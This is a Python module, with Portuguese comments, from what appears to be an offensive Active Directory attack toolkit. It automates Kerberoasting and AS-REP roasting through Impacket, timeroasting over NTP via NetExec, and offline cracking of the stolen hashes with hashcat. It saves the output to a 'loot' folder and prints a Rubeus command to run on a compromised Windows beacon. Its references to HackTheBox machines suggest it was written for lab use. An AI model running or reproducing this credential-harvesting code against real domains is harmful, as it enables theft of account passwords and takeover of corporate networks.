import subprocess
from pathlib import Path
from rich.console import Console
from .opsec import print_phase_info

console = Console()

WORDLIST = Path.home() / "Tools/Wordlists/wordsList"


def _run(cmd: list[str], dry_run: bool = False) -> tuple[int, str, str]:
    console.print(f"[dim]$ {' '.join(cmd)}[/dim]")
    if dry_run:
        return 0, "", ""
    r = subprocess.run(cmd, capture_output=True, text=True)
    if r.stdout:
        console.print(r.stdout, end="")
    if r.returncode != 0 and r.stderr:
        console.print(f"[red]{r.stderr}[/red]", end="")
    return r.returncode, r.stdout, r.stderr


def kerberoast(domain: str, dc: str, user: str, password: str | None,
               ntlm_hash: str | None, loot_dir: Path,
               mode: str, dry_run: bool = False) -> Path | None:
    print_phase_info("kerb", mode)
    out = loot_dir / "hashes" / "kerberoast.hash"
    out.parent.mkdir(parents=True, exist_ok=True)

    if mode == "aggressive":
        console.print("[yellow][!] Modo aggressive usa Rubeus.exe — requer acesso ao beacon/sessão Windows.[/yellow]")
        console.print("[dim]    Execute no alvo: Rubeus.exe kerberoast /outfile:kerb.hash /nowrap[/dim]")
        console.print("[dim]    Depois importe com: --phase kerb --import-hash <arquivo>[/dim]")
        return None

    # stealth — GetUserSPNs via Impacket
    if password:
        target = f"{domain}/{user}:{password}"
    elif ntlm_hash:
        lm, nt = _split_hash(ntlm_hash)
        target = f"{domain}/{user}"
    else:
        console.print("[red][-] Precisa de senha ou hash.[/red]")
        return None

    cmd = ["impacket-GetUserSPNs", target, "-dc-ip", dc, "-request", "-outputfile", str(out)]
    if ntlm_hash:
        lm, nt = _split_hash(ntlm_hash)
        cmd += ["-hashes", f"{lm}:{nt}"]

    rc, _, _ = _run(cmd, dry_run)
    if dry_run:
        return out

    if rc != 0 or not out.exists() or out.stat().st_size == 0:
        console.print("[yellow][!] Nenhum SPN encontrado ou erro na coleta.[/yellow]")
        return None

    lines = [l for l in out.read_text().splitlines() if l.startswith("$krb5tgs$")]
    console.print(f"[green][+] {len(lines)} hashes Kerberoast coletados → {out}[/green]")
    return out


def asrep_roast(domain: str, dc: str, users_file: Path | None,
                loot_dir: Path, dry_run: bool = False) -> Path | None:
    out = loot_dir / "hashes" / "asrep.hash"
    out.parent.mkdir(parents=True, exist_ok=True)

    if users_file is None or not users_file.exists():
        console.print("[yellow][!] AS-REP: sem arquivo de usuários. Pulando.[/yellow]")
        return None

    cmd = [
        "impacket-GetNPUsers",
        f"{domain}/",
        "-usersfile", str(users_file),
        "-dc-ip", dc,
        "-format", "hashcat",
        "-outputfile", str(out),
    ]
    rc, _, _ = _run(cmd, dry_run)
    if dry_run:
        return out

    if not out.exists() or out.stat().st_size == 0:
        console.print("[yellow][!] Nenhum usuário AS-REP roastable encontrado.[/yellow]")
        return None

    lines = [l for l in out.read_text().splitlines() if l.startswith("$krb5asrep$")]
    console.print(f"[green][+] {len(lines)} hashes AS-REP coletados → {out}[/green]")
    return out


def timeroast(dc_ip: str, domain: str, user: str, password: str | None,
              ntlm_hash: str | None, loot_dir: Path,
              dry_run: bool = False) -> Path | None:
    """
    Timeroast (CVE-2020-23064) — extrai hashes NTLM via NTP sem autenticação.
    Funciona contra contas de computador com RID ≤ 1000 (pre-2000).
    Ref: hercules.htb — obteve NT hash de DC01$ via NTP port 123.
    Combinar com hashcat -m 31300 para crack offline.
    """
    console.print(f"\n[cyan][*] Timeroast → {dc_ip} (NTP port 123, sem autenticação)[/cyan]")
    out = loot_dir / "hashes" / "timeroast.hash"
    out.parent.mkdir(parents=True, exist_ok=True)

    cmd = ["nxc", "ntp", dc_ip, "-M", "timeroast", "-o", f"OUTPUTFILE={out}"]
    if password:
        cmd += ["-u", user, "-p", password, "-d", domain]
    elif ntlm_hash:
        cmd += ["-u", user, "-H", ntlm_hash, "-d", domain]

    rc, stdout, _ = _run(cmd, dry_run)
    if dry_run:
        return out

    if out.exists() and out.stat().st_size > 0:
        lines = [l for l in out.read_text().splitlines() if l.strip()]
        console.print(f"[green][+] {len(lines)} hash(es) Timeroast → {out}[/green]")
        console.print(f"[dim]    Crack: hashcat -m 31300 {out} <wordlist>[/dim]")
        return out

    console.print("[yellow][!] Timeroast: nenhum hash obtido. Verificar porta NTP 123.[/yellow]")
    return None


def crack_pbkdf2(hash_file: Path, out_file: Path,
                 dry_run: bool = False, no_crack: bool = False) -> list[tuple[str, str]]:
    """
    Crack PBKDF2-HMAC-SHA1 hashes (hashcat -m 10900).
    Ref: interpreter.htb — Mirth Connect usa PBKDF2, formato diferente do bcrypt.
    Digester.java armazena: pbkdf2WithHmacSha512$<iter>$<salt>$<hash>
    Converter para hashcat com: sha512:iterations:salt_b64:hash_b64
    """
    if no_crack:
        console.print("[dim][*] --no-crack ativo, pulando hashcat PBKDF2.[/dim]")
        return []
    if not hash_file.exists() or hash_file.stat().st_size == 0:
        return []

    console.print(f"[cyan][*] Cracking PBKDF2 (-m 10900)...[/cyan]")
    cmd = [
        "hashcat", "-m", "10900",
        str(hash_file),
        str(WORDLIST),
        "--force", "-q",
        "-o", str(out_file),
        "--outfile-format", "2",
    ]
    _run(cmd, dry_run)

    if dry_run or not out_file.exists():
        return []

    pairs = []
    for line in out_file.read_text().splitlines():
        if ":" in line:
            pw = line.split(":")[-1].strip()
            h = ":".join(line.split(":")[:-1])
            pairs.append((h, pw))

    console.print(f"[green][+] {len(pairs)} PBKDF2 crackeado(s) → {out_file}[/green]")
    return pairs


def crack_hashes(hash_file: Path, mode_id: int, out_file: Path,
                 dry_run: bool = False, no_crack: bool = False) -> list[tuple[str, str]]:
    if no_crack:
        console.print("[dim][*] --no-crack ativo, pulando hashcat.[/dim]")
        return []
    if not hash_file.exists() or hash_file.stat().st_size == 0:
        return []

    label = "Kerberoast (-m 13100)" if mode_id == 13100 else "AS-REP (-m 18200)"
    console.print(f"[cyan][*] Cracking {label}...[/cyan]")

    cmd = [
        "hashcat",
        "-m", str(mode_id),
        str(hash_file),
        str(WORDLIST),
        "--force",
        "-q",
        "-o", str(out_file),
        "--outfile-format", "2",
    ]
    _run(cmd, dry_run)

    if dry_run or not out_file.exists():
        return []

    pairs = []
    for line in out_file.read_text().splitlines():
        if ":" in line:
            pw = line.split(":")[-1].strip()
            h = ":".join(line.split(":")[:-1])
            pairs.append((h, pw))

    console.print(f"[green][+] {len(pairs)} senha(s) crackeada(s) → {out_file}[/green]")
    return pairs


def _split_hash(h: str) -> tuple[str, str]:
    if ":" in h:
        parts = h.split(":")
        if len(parts) == 2:
            return parts[0] or "aad3b435b51404eeaad3b435b51404ee", parts[1]
        return parts[0], parts[-1]
    return "aad3b435b51404eeaad3b435b51404ee", h
